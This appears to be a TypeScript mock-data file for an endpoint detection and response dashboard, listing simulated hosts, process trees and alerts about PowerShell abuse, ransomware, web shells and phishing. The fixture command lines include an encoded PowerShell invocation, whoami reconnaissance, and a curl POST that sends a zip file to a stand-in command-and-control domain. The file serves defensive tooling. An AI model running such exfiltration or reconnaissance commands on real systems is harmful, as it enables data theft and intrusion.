import { EDREndpoint, EDRProcess, EDRAlert } from '../types';

const makeProcessTree = (suspicious: boolean): EDRProcess[] => [
  { pid: 1, name: 'System', path: 'NT Kernel', user: 'SYSTEM', cpu: 0.1, memory: 4, parentPid: 0, status: 'running', isSuspicious: false, startTime: '2026-02-15T06:00:00Z' },
  { pid: 4, name: 'smss.exe', path: 'C:\\Windows\\System32\\smss.exe', user: 'SYSTEM', cpu: 0, memory: 1, parentPid: 1, status: 'running', isSuspicious: false, startTime: '2026-02-15T06:00:01Z' },
  { pid: 456, name: 'explorer.exe', path: 'C:\\Windows\\explorer.exe', user: 'john.doe', cpu: 2.1, memory: 85, parentPid: 4, status: 'running', isSuspicious: false, startTime: '2026-02-16T07:45:00Z' },
  ...(suspicious ? [
    { pid: 4892, name: 'powershell.exe', path: 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe', user: 'john.doe', cpu: 45.2, memory: 312, parentPid: 456, status: 'running' as const, isSuspicious: true, threatIndicators: ['Encoded command', 'Network callback', 'Memory injection'], commandLine: 'powershell.exe -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA...', hash: 'a1b2c3d4e5f6...', startTime: '2026-02-16T08:13:10Z',
      children: [
        { pid: 5120, name: 'cmd.exe', path: 'C:\\Windows\\System32\\cmd.exe', user: 'john.doe', cpu: 1.5, memory: 12, parentPid: 4892, status: 'running' as const, isSuspicious: true, threatIndicators: ['Child of suspicious PowerShell'], commandLine: 'cmd.exe /c whoami /all > C:\\Users\\john.doe\\AppData\\Local\\Temp\\info.txt', startTime: '2026-02-16T08:13:15Z' },
        { pid: 5234, name: 'curl.exe', path: 'C:\\Windows\\System32\\curl.exe', user: 'john.doe', cpu: 8.3, memory: 45, parentPid: 4892, status: 'running' as const, isSuspicious: true, threatIndicators: ['Data exfiltration', 'C2 communication'], commandLine: 'curl.exe -X POST https://update-service-cdn.xyz/api/sync -d @C:\\Users\\john.doe\\collected_data.zip', startTime: '2026-02-16T08:14:00Z' },
      ]
    },
  ] : []),
];

export const edrEndpoints: EDREndpoint[] = [
  { id: 'EP-001', hostname: 'WKS-FINANCE-03', os: 'Windows 11', osVersion: '23H2', status: 'compromised', lastSeen: '2026-02-16T08:20:00Z', agentVersion: '7.2.1', ip: '10.0.2.100', user: 'john.doe', department: 'Finance', riskScore: 95, alertCount: 3, processes: makeProcessTree(true) },
  { id: 'EP-002', hostname: 'WKS-HR-07', os: 'Windows 11', osVersion: '23H2', status: 'compromised', lastSeen: '2026-02-16T08:19:30Z', agentVersion: '7.2.1', ip: '10.0.2.55', user: 'm.patel', department: 'HR', riskScore: 92, alertCount: 2, processes: [
    { pid: 1, name: 'System', path: 'NT Kernel', user: 'SYSTEM', cpu: 0.1, memory: 4, parentPid: 0, status: 'running', isSuspicious: false, startTime: '2026-02-15T06:00:00Z' },
    { pid: 7234, name: 'svchost_update.exe', path: 'C:\\Users\\m.patel\\AppData\\Local\\Temp\\svchost_update.exe', user: 'm.patel', cpu: 78.5, memory: 450, parentPid: 456, status: 'running', isSuspicious: true, threatIndicators: ['Masquerading as svchost', 'File encryption activity', 'Persistence mechanism'], commandLine: 'svchost_update.exe --encrypt-all --ext=.encrypted', hash: 'f7a8b9c0d1e2...', startTime: '2026-02-16T08:18:00Z' },
  ]},
  { id: 'EP-003', hostname: 'SRV-DB-01', os: 'Ubuntu Server', osVersion: '22.04 LTS', status: 'online', lastSeen: '2026-02-16T08:20:00Z', agentVersion: '7.2.1', ip: '10.0.1.50', user: 'root', department: 'IT', riskScore: 35, alertCount: 1, processes: [
    { pid: 1, name: 'systemd', path: '/usr/lib/systemd/systemd', user: 'root', cpu: 0.1, memory: 12, parentPid: 0, status: 'running', isSuspicious: false, startTime: '2026-02-10T00:00:00Z' },
    { pid: 1234, name: 'postgres', path: '/usr/bin/postgres', user: 'postgres', cpu: 15.2, memory: 512, parentPid: 1, status: 'running', isSuspicious: false, startTime: '2026-02-10T00:01:00Z' },
  ]},
  { id: 'EP-004', hostname: 'WKS-IT-01', os: 'Windows 11', osVersion: '23H2', status: 'online', lastSeen: '2026-02-16T08:20:00Z', agentVersion: '7.2.1', ip: '10.0.1.22', user: 'admin.jones', department: 'IT', riskScore: 15, alertCount: 0, processes: makeProcessTree(false) },
  { id: 'EP-005', hostname: 'WKS-DEV-12', os: 'macOS', osVersion: 'Sonoma 14.3', status: 'online', lastSeen: '2026-02-16T08:18:00Z', agentVersion: '7.2.0', ip: '10.0.3.88', user: 's.singh', department: 'Engineering', riskScore: 22, alertCount: 0, processes: [] },
  { id: 'EP-006', hostname: 'SRV-WEB-01', os: 'Ubuntu Server', osVersion: '22.04 LTS', status: 'online', lastSeen: '2026-02-16T08:20:00Z', agentVersion: '7.2.1', ip: '10.0.1.80', user: 'www-data', department: 'IT', riskScore: 55, alertCount: 1, processes: [] },
  { id: 'EP-007', hostname: 'WKS-EXEC-01', os: 'Windows 11', osVersion: '23H2', status: 'offline', lastSeen: '2026-02-16T06:30:00Z', agentVersion: '7.1.9', ip: '10.0.5.10', user: 'ceo.kumar', department: 'Executive', riskScore: 8, alertCount: 0, processes: [] },
  { id: 'EP-008', hostname: 'SRV-MAIL-01', os: 'Windows Server', osVersion: '2022', status: 'online', lastSeen: '2026-02-16T08:20:00Z', agentVersion: '7.2.1', ip: '10.0.1.30', user: 'SYSTEM', department: 'IT', riskScore: 40, alertCount: 1, processes: [] },
];

export const edrAlerts: EDRAlert[] = [
  { id: 'EDR-001', timestamp: '2026-02-16T08:13:12Z', endpointId: 'EP-001', hostname: 'WKS-FINANCE-03', severity: 'critical', threatType: 'Living off the Land (LOLBin)', description: 'Encoded PowerShell execution spawning reconnaissance commands and data staging', status: 'new', mitreTechnique: 'T1059.001', filePath: 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe', processName: 'powershell.exe', recommendation: 'Isolate endpoint immediately. Collect memory dump. Check for lateral movement.' },
  { id: 'EDR-002', timestamp: '2026-02-16T08:14:02Z', endpointId: 'EP-001', hostname: 'WKS-FINANCE-03', severity: 'high', threatType: 'Data Exfiltration', description: 'Large data upload to uncategorized external domain via curl.exe', status: 'new', mitreTechnique: 'T1041', filePath: 'C:\\Windows\\System32\\curl.exe', processName: 'curl.exe', recommendation: 'Block destination IP/domain at firewall. Preserve network captures.' },
  { id: 'EDR-003', timestamp: '2026-02-16T08:18:02Z', endpointId: 'EP-002', hostname: 'WKS-HR-07', severity: 'critical', threatType: 'Ransomware', description: 'Mass file encryption detected - svchost_update.exe masquerading as system process', status: 'new', mitreTechnique: 'T1486', filePath: 'C:\\Users\\m.patel\\AppData\\Local\\Temp\\svchost_update.exe', fileHash: 'f7a8b9c0d1e2...', processName: 'svchost_update.exe', recommendation: 'Isolate endpoint. Do NOT restart. Preserve encryption artifacts for decryption analysis.' },
  { id: 'EDR-004', timestamp: '2026-02-16T08:16:48Z', endpointId: 'EP-006', hostname: 'SRV-WEB-01', severity: 'high', threatType: 'Web Shell', description: 'Suspicious PHP file created in web root after SQL injection attempts', status: 'new', mitreTechnique: 'T1505.003', filePath: '/var/www/html/.system_health.php', processName: 'apache2', recommendation: 'Remove web shell. Audit web application for vulnerabilities. Review access logs.' },
  { id: 'EDR-005', timestamp: '2026-02-16T08:17:18Z', endpointId: 'EP-008', hostname: 'SRV-MAIL-01', severity: 'medium', threatType: 'Suspicious Email Attachment', description: 'Malicious macro-enabled document detected and quarantined', status: 'investigating', mitreTechnique: 'T1566.001', filePath: 'C:\\Quarantine\\salary_update.xlsm', processName: 'msexchange.exe', recommendation: 'Confirm quarantine. Check if any user opened the attachment. Review email gateway rules.' },
];
